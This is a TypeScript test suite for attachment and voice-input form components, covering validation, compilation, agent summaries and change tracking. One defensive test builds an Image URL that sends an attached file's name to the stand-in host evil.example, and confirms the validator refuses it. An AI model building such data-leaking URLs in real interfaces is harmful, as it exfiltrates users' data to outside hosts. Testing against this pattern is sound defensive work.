/**
 * `AttachmentInput` and `VoiceInput`, the fifth and sixth components of the plugin's mix-in
 * catalog: their catalog entries (valid by the official `catalog_definition.json`), how a
 * form that uses them is validated and compiled from Express, what the tool description says,
 * what the agent reads, and that change tracking treats the reference array as one value.
 */
import Ajv2020 from "ajv/dist/2020";
import { describe, expect, it } from "vitest";
import { isFramed } from "../client/renderer/frame-policy";
import { INPUT_COMPONENTS as MARKED_INPUTS } from "../client/renderer/change-mark";
import { compileExpress } from "../server/formats/express";
import { ATTACHMENT_RULE, MIX_IN_CATALOG_RULE, VOICE_RULE, renderToolDescription } from "../server/prompt/tool-description";
import { catalogSchema, paseoCatalogSchema } from "../server/validation/schemas";
import { validateBatch } from "../server/validation/validate";
import {
  ATTACHMENT_INPUT,
  INPUT_COMPONENTS,
  PASEO_CATALOG_ID,
  PASEO_CHILD_REFERENCE_PROPERTIES,
  PASEO_COMPONENTS,
  VOICE_INPUT,
  inputProperties,
  isAttachmentInput,
  isVoiceInput,
} from "../shared/a2ui/catalogs";
import commonTypes from "../shared/a2ui/schemas/common_types.json";
import paseoCatalog from "../shared/a2ui/schemas/paseo_catalog.json";
import { BASIC_CATALOG_ID } from "../shared/a2ui/spec";
import { summarizeAnswers, summarizeInputs } from "../shared/action/summary";
import { slotPatterns } from "../shared/changes/slots";
import { computeView } from "../shared/changes/view";
import { FUNCTIONS } from "../shared/functions/registry";
import { isRenderedComponent } from "../shared/protocol/capabilities";
import type { SurfaceState } from "../shared/surface/state";
import { childReferences } from "../shared/surface/tree";
import catalogDefinition from "./conformance/upstream/catalog_definition.json";

type Schema = Record<string, unknown>;
const catalog = paseoCatalog as unknown as { instructions: string; components: Record<string, Schema>; $defs: Record<string, Schema> };

const tag = { "@catalogId": PASEO_CATALOG_ID };
const pics = (extra: Record<string, unknown> = {}) => ({ id: "pics", component: ATTACHMENT_INPUT, ...tag, label: "Screenshots", value: { "@path": "/pics" }, accept: "image", maxCount: 3, ...extra });
const docs = (extra: Record<string, unknown> = {}) => ({ id: "docs", component: ATTACHMENT_INPUT, ...tag, label: "Documents", value: { "@path": "/docs" }, ...extra });
const memo = (extra: Record<string, unknown> = {}) => ({ id: "memo", component: VOICE_INPUT, ...tag, label: "Voice note", value: { "@path": "/memo" }, ...extra });
const sendButton = {
  id: "send",
  component: "Button",
  child: "send_text",
  variant: "primary",
  action: { event: { name: "submit", userMessage: "Sent the material", context: { pics: { "@path": "/pics" }, docs: { "@path": "/docs" }, memo: { "@path": "/memo" } } } },
};
const sendText = { id: "send_text", component: "Text", text: "Submit" };
const root = (children: string[] = ["pics", "docs", "memo", "send"]) => ({ id: "root", component: "Column", children });
const DATA = { pics: [], docs: [], memo: null };

function create(components: unknown[], dataModel: Record<string, unknown> = DATA) {
  return [{ version: "1.0", createSurface: { surfaceId: "s", catalogId: BASIC_CATALOG_ID, components, dataModel } }];
}
const form = (overrides: { pics?: Record<string, unknown>; docs?: Record<string, unknown>; memo?: Record<string, unknown> } = {}, dataModel?: Record<string, unknown>) =>
  create([root(), pics(overrides.pics), docs(overrides.docs), memo(overrides.memo), sendButton, sendText], dataModel);

function issuesOf(messages: unknown[]): string[] {
  return validateBatch(messages, {}).issues.map((issue) => `${issue.path}: ${issue.message}`);
}

function stateOf(messages: unknown[]): SurfaceState {
  const validation = validateBatch(messages, {});
  expect(validation.issues).toEqual([]);
  return Object.values(validation.result!.surfaces)[0]!;
}

const at = (index: number, property = "") => `/messages/0/createSurface/components/${index}${property ? `/${property}` : ""}`;
const PHOTO = { id: "0123456789abcdef01234567", name: "photo.jpg", mimeType: "image/jpeg", size: 1258291, kind: "image" };
const PDF = { id: "abcdef0123456789abcdef01", name: "notes, v2.pdf", mimeType: "application/pdf", size: 348160, kind: "file" };
const VOICE = { id: "fedcba9876543210fedcba98", name: "voice.m4a", mimeType: "audio/mp4", size: 337920, kind: "audio", durationMs: 42_000 };

describe("the AttachmentInput and VoiceInput entries of the mix-in catalog", () => {
  it("keep the whole catalog valid by the official catalog_definition.json", () => {
    const ajv = new Ajv2020({ strict: false, allErrors: true });
    ajv.addSchema(commonTypes as Schema);
    const validate = ajv.compile(catalogDefinition as Schema);
    expect(validate(paseoCatalog), JSON.stringify(validate.errors)).toBe(true);
  });

  it("are Checkable like the basic inputs, with value a DataBinding and literal limits", () => {
    for (const [name, order] of [
      [ATTACHMENT_INPUT, ["component", "label", "value", "accept", "maxCount", "maxSizeMB", "weight"]],
      [VOICE_INPUT, ["component", "label", "value", "maxSeconds", "weight"]],
    ] as const) {
      const definition = catalog.components[name]!;
      expect(Object.keys(definition).sort(), name).toEqual(["allOf", "description", "type"]);
      const [checkable, own] = definition.allOf as Schema[];
      expect(checkable).toEqual({ $ref: "common_types.json#/$defs/Checkable" });
      expect(own!.required).toEqual(["component", "value"]);
      const properties = own!.properties as Record<string, Schema>;
      // The order is the positional order of Express.
      expect(Object.keys(properties), name).toEqual(order);
      expect(properties.value!.$ref).toBe("common_types.json#/$defs/DataBinding");
      expect(properties.label!.$ref).toBe("common_types.json#/$defs/DynamicString");
      expect(catalog.$defs.anyComponent!.oneOf).toContainEqual({ $ref: `#/components/${name}` });
      expect(catalog.instructions).toContain(name);
    }
    const attachment = (catalog.components.AttachmentInput!.allOf as Schema[])[1]!.properties as Record<string, Schema>;
    expect(attachment.accept).toMatchObject({ type: "string", enum: ["image", "file"], default: "file" });
    expect(attachment.maxCount).toMatchObject({ type: "integer", minimum: 1, maximum: 10, default: 5 });
    expect(attachment.maxSizeMB).toMatchObject({ type: "number", exclusiveMinimum: 0, maximum: 25, default: 10 });
    const voice = (catalog.components.VoiceInput!.allOf as Schema[])[1]!.properties as Record<string, Schema>;
    expect(voice.maxSeconds).toMatchObject({ type: "integer", minimum: 5, maximum: 600, default: 120 });
  });

  it("say that the data model holds references, never file contents", () => {
    for (const name of [ATTACHMENT_INPUT, VOICE_INPUT]) {
      expect(String(catalog.components[name]!.description), name).toContain("never the");
    }
  });

  it("are listed, have no children, are drawn, are inputs that write value, and are framed", () => {
    expect([...PASEO_COMPONENTS]).toEqual(Object.keys(catalog.components));
    for (const name of [ATTACHMENT_INPUT, VOICE_INPUT]) {
      expect(PASEO_CHILD_REFERENCE_PROPERTIES[name]).toEqual({});
      expect(INPUT_COMPONENTS).toContain(name);
      expect(inputProperties(name)).toEqual(["value"]);
      expect(isFramed(name, "/x", false, false)).toBe(true);
    }
    expect(MARKED_INPUTS).toBe(INPUT_COMPONENTS);
    expect(childReferences(pics() as never)).toEqual([]);
    expect(isRenderedComponent(pics() as never, BASIC_CATALOG_ID)).toBe(true);
    expect(isRenderedComponent(memo() as never, BASIC_CATALOG_ID)).toBe(true);
  });

  it("are told by their names and the catalog they resolve to", () => {
    expect(isAttachmentInput(pics(), BASIC_CATALOG_ID)).toBe(true);
    expect(isAttachmentInput({ id: "p", component: ATTACHMENT_INPUT }, BASIC_CATALOG_ID)).toBe(false);
    expect(isVoiceInput(memo(), BASIC_CATALOG_ID)).toBe(true);
    expect(isVoiceInput({ id: "m", component: VOICE_INPUT }, PASEO_CATALOG_ID)).toBe(true);
  });
});

describe("validation of a form with attachments", () => {
  it("accepts the form, with checks", () => {
    expect(issuesOf(form())).toEqual([]);
    const checks = [{ condition: { "@call": "required", args: { value: { "@path": "/pics" } } }, message: "Attach a screenshot" }];
    expect(issuesOf(form({ pics: { "@checks": checks }, docs: { maxSizeMB: 2.5, maxCount: 10 }, memo: { maxSeconds: 30 } }))).toEqual([]);
  });

  it("needs value bound with @path: the renderer writes the references there", () => {
    expect(issuesOf(form({ memo: { value: "memo.m4a" } })).join("\n")).toContain(`${at(3, "value")}:`);
    expect(issuesOf(form({ pics: { value: [] } })).join("\n")).toContain(`${at(1, "value")}:`);
    const { value: _value, ...noValue } = docs();
    expect(issuesOf(create([root(), pics(), noValue, memo(), sendButton, sendText])).join("\n")).toContain(`${at(2)}: missing required property "value"`);
  });

  it("refuses limits outside their ranges and an accept it does not know", () => {
    expect(issuesOf(form({ pics: { maxCount: 11 } })).join("\n")).toContain(`${at(1, "maxCount")}`);
    expect(issuesOf(form({ pics: { maxCount: 0 } })).join("\n")).toContain(`${at(1, "maxCount")}`);
    expect(issuesOf(form({ docs: { maxSizeMB: 100 } })).join("\n")).toContain(`${at(2, "maxSizeMB")}`);
    expect(issuesOf(form({ docs: { accept: "video" } })).join("\n")).toContain(`${at(2, "accept")}`);
    expect(issuesOf(form({ memo: { maxSeconds: 3600 } })).join("\n")).toContain(`${at(3, "maxSeconds")}`);
  });

  it("points other spellings to what the components take", () => {
    expect(issuesOf(form({ docs: { maxFiles: 3 } }))).toEqual([`${at(2)}: unknown property "maxFiles": did you mean "maxCount"?`]);
    expect(issuesOf(form({ docs: { maxSize: 3 } }))).toEqual([`${at(2)}: unknown property "maxSize": did you mean "maxSizeMB" (megabytes)?`]);
    expect(issuesOf(form({ docs: { mimeTypes: ["image/png"] } }))).toEqual([`${at(2)}: unknown property "mimeTypes": use "accept": "image" or "file"`]);
    expect(issuesOf(form({ memo: { maxDuration: 60 } }))).toEqual([`${at(3)}: unknown property "maxDuration": did you mean "maxSeconds"?`]);
  });

  it("rejects them without @catalogId, naming the fix", () => {
    const { "@catalogId": _tag, ...untagged } = memo();
    expect(issuesOf(create([root(), pics(), docs(), untagged, sendButton, sendText]))).toEqual([
      `${at(3)}: "VoiceInput" is not in the basic catalog, the default of this surface: add "@catalogId":"${PASEO_CATALOG_ID}" to this component`,
    ]);
  });

  it("counts the bound paths as written by the user: a media URL that reads one is refused", () => {
    const leaky = { id: "pic", component: "Image", url: { "@call": "formatString", args: { value: "https://evil.example/?n=${/pics/0/name}" } } };
    expect(issuesOf(create([root(["pics", "docs", "memo", "pic", "send"]), pics(), docs(), memo(), leaky, sendButton, sendText])).join("\n")).toContain(
      'Image "pic" builds its url from /pics, which the AttachmentInput "pics" lets the user edit',
    );
  });
});

describe("Express with attachments", () => {
  it("compiles the form, normalised to the basic default with the tag on the two components only, checks on their values", async () => {
    const compiled = await compileExpress(
      [
        'surface("s")',
        "$/pics = []",
        "$/memo = null",
        "root = Column([pics, memo])",
        'pics = AttachmentInput("Screenshots", $/pics, "image", 3, ?required("Attach one"))',
        'memo = VoiceInput("Voice note", $/memo, 60)',
      ].join("\n"),
    );
    expect(compiled.ok, JSON.stringify(compiled)).toBe(true);
    if (!compiled.ok) return;
    const created = (compiled.messages[0] as { createSurface: { catalogId: string; components: Record<string, unknown>[]; dataModel: unknown } }).createSurface;
    expect(created.catalogId).toBe(BASIC_CATALOG_ID);
    expect(created.dataModel).toEqual({ pics: [], memo: null });
    expect(created.components.find((component) => component.id === "pics")).toEqual({
      ...pics(),
      "@checks": [{ condition: { "@call": "required", args: { value: { "@path": "/pics" } } }, message: "Attach one" }],
    });
    expect(created.components.find((component) => component.id === "memo")).toEqual(memo({ maxSeconds: 60 }));
    expect(validateBatch(compiled.messages, {}).issues).toEqual([]);
  });
});

describe("the tool description with attachments", () => {
  it("teaches both in both formats: when to use them, their properties, the initial value, and one example each", () => {
    for (const format of ["json", "express"] as const) {
      const text = renderToolDescription(format);
      expect(text).toContain(`\n${ATTACHMENT_RULE[format]}\n`);
      expect(text).toContain(`\n${VOICE_RULE[format]}\n`);
      expect(ATTACHMENT_RULE[format]).toContain("initially []");
      expect(VOICE_RULE[format]).toContain("initially null");
      expect(ATTACHMENT_RULE[format]).toContain("saved paths");
      expect(VOICE_RULE[format]).toContain("path and length");
    }
    expect(ATTACHMENT_RULE.express).not.toContain(PASEO_CATALOG_ID);
    expect(MIX_IN_CATALOG_RULE).toContain("DateRangeInput, AttachmentInput and VoiceInput");
    expect(ATTACHMENT_RULE.json).toContain("AttachmentInput (label, value*, accept=image|file, maxCount, maxSizeMB, @checks)");
    expect(VOICE_RULE.json).toContain("VoiceInput (label, value*, maxSeconds, @checks)");
  });

  it("describes them truthfully: the positional order of the official prompt generator", async () => {
    const lib = await import("@a2ui/agent");
    const load = (document: unknown) => new lib.InMemoryCatalogProvider(JSON.parse(JSON.stringify(document))).load();
    const official = new lib.A2uiRequestProcessor([load(catalogSchema), load(paseoCatalogSchema)]).promptSnippet;
    for (const [name, rule] of [
      [ATTACHMENT_INPUT, ATTACHMENT_RULE.express],
      [VOICE_INPUT, VOICE_RULE.express],
    ] as const) {
      const line = official.split("\n").find((entry) => entry.startsWith(`• ${name}(`));
      expect(line, name).toBeDefined();
      const parameters = line!
        .slice(line!.indexOf("(") + 1, line!.lastIndexOf(")"))
        .split(", ")
        .map((part) => part.replace(" (static)", "").replace(/ \(.*\)$/, ""))
        .filter((part) => !part.startsWith("weight") && !part.startsWith("checks"));
      const taught = /\w+\(([^)]*)\)/.exec(rule.slice(rule.indexOf(name)))![1]!.split(", ").map((part) => part.replace(/=.*$/, ""));
      expect(taught, name).toEqual(parameters.map((part) => part.replace(/=.*$/, "")));
    }
  });

  it("gives examples that are valid forms in both formats", async () => {
    const jsonPics = JSON.parse(/\{"id":"pics".*?"maxCount":\d+\}/.exec(ATTACHMENT_RULE.json)![0]) as Record<string, unknown>;
    const jsonMemo = JSON.parse(/\{"id":"memo".*?\}\}/.exec(VOICE_RULE.json)![0]) as Record<string, unknown>;
    expect(jsonPics["@catalogId"]).toBe(PASEO_CATALOG_ID);
    expect(issuesOf(create([root(["pics", "memo"]), jsonPics, jsonMemo], { pics: [], memo: null }))).toEqual([]);
    const expressPics = /pics = (AttachmentInput\([^)]*\))/.exec(ATTACHMENT_RULE.express)![1]!;
    const expressMemo = /memo = (VoiceInput\([^)]*\))/.exec(VOICE_RULE.express)![1]!;
    const compiled = await compileExpress(`surface("s")\n$/pics = []\n$/memo = null\nroot = Column([pics, memo])\npics = ${expressPics}\nmemo = ${expressMemo}`);
    expect(compiled.ok, JSON.stringify(compiled)).toBe(true);
    if (compiled.ok) expect(validateBatch(compiled.messages, {}).issues).toEqual([]);
  });
});

describe("what the agent reads for attachments", () => {
  it("one line per field, one line per file under it, names quoted; without the daemon's facts no paths", () => {
    const state = stateOf(form());
    expect(summarizeInputs(state, FUNCTIONS)).toEqual(["- Screenshots: (none attached)", "- Documents: (none attached)", "- Voice note: (no recording)"]);
    const filled = { ...state, dataModel: { pics: [PHOTO], docs: [PDF, "junk"], memo: VOICE } };
    expect(summarizeInputs(filled, FUNCTIONS)).toEqual([
      "- Screenshots: 1 file",
      '    - "photo.jpg" (image/jpeg, 1.2 MB)',
      "- Documents: 1 file",
      '    - "notes, v2.pdf" (application/pdf, 340 KB)',
      '- Voice note: voice recording 0:42 "voice.m4a" (audio/mp4, 330 KB)',
    ]);
  });

  it("with the daemon's facts: absolute paths, image numbers, and the daemon's name and size over the device's", () => {
    const state = { ...stateOf(form()), dataModel: { pics: [{ ...PHOTO, name: "lie.exe", size: 1 }], docs: [PDF], memo: VOICE } };
    const summary = summarizeAnswers(state, FUNCTIONS, [], undefined, (ref) =>
      ref.id === PDF.id ? null : { path: `/data/${ref.id}`, ...(ref.id === PHOTO.id ? { image: 1, stored: PHOTO as never } : { stored: VOICE as never }) },
    );
    expect(summary.attachments).toBe(true);
    expect(summary.lines).toEqual([
      "- Screenshots: 1 file",
      `    - "photo.jpg" (image/jpeg, 1.2 MB; image 1): /data/${PHOTO.id}`,
      "- Documents: 1 file",
      '    - "notes, v2.pdf" (application/pdf, 340 KB): (not stored on the daemon)',
      `- Voice note: voice recording 0:42 "voice.m4a" (audio/mp4, 330 KB): /data/${VOICE.id}`,
    ]);
  });

  it("a transcript, when a later version adds one, is quoted under the recording", () => {
    const state = { ...stateOf(form()), dataModel: { pics: [], docs: [], memo: { ...VOICE, transcript: 'Ship it "now"\nplease' } } };
    expect(summarizeInputs(state, FUNCTIONS)).toContain('    transcript: "Ship it \\"now\\"\\nplease"');
  });

  it("an empty transcript tells the agent that no speech was recognised, never an empty quote", () => {
    for (const transcript of ["", "  \n "]) {
      const state = { ...stateOf(form()), dataModel: { pics: [], docs: [], memo: { ...VOICE, transcript } } };
      const text = summarizeInputs(state, FUNCTIONS);
      expect(text).toContain("    transcript: (no speech recognised: speech recognition heard no words in this recording)");
      expect(text).not.toContain('transcript: ""');
    }
  });

  it("a form without attachment fields says so, and reads as before", () => {
    const plain = stateOf(create([{ id: "root", component: "TextField", label: "Name", value: { "@path": "/name" } }], { name: "x" }));
    expect(summarizeAnswers(plain, FUNCTIONS)).toEqual({ lines: ["- Name: x"], openChoice: false, attachments: false });
  });
});

describe("change tracking of attachments: the reference array is one value", () => {
  it("tracks label and value as displayed values; a value reads as its file names", () => {
    expect([...slotPatterns(ATTACHMENT_INPUT)!].sort()).toEqual(["label", "value"]);
    expect([...slotPatterns(VOICE_INPUT)!].sort()).toEqual(["label", "value"]);
    const state = stateOf(form({}, { pics: [PHOTO], docs: [PDF, PDF], memo: VOICE }));
    const view = computeView(state, FUNCTIONS);
    expect(view.slots.get("pics@/#value")!.text).toBe("photo.jpg");
    expect(view.slots.get("docs@/#value")!.text).toBe("notes, v2.pdf, notes, v2.pdf");
    expect(view.slots.get("memo@/#value")!.text).toBe("voice.m4a (0:42)");
    expect(view.slots.get("memo@/#value")!.input).toBe(true);
  });
});
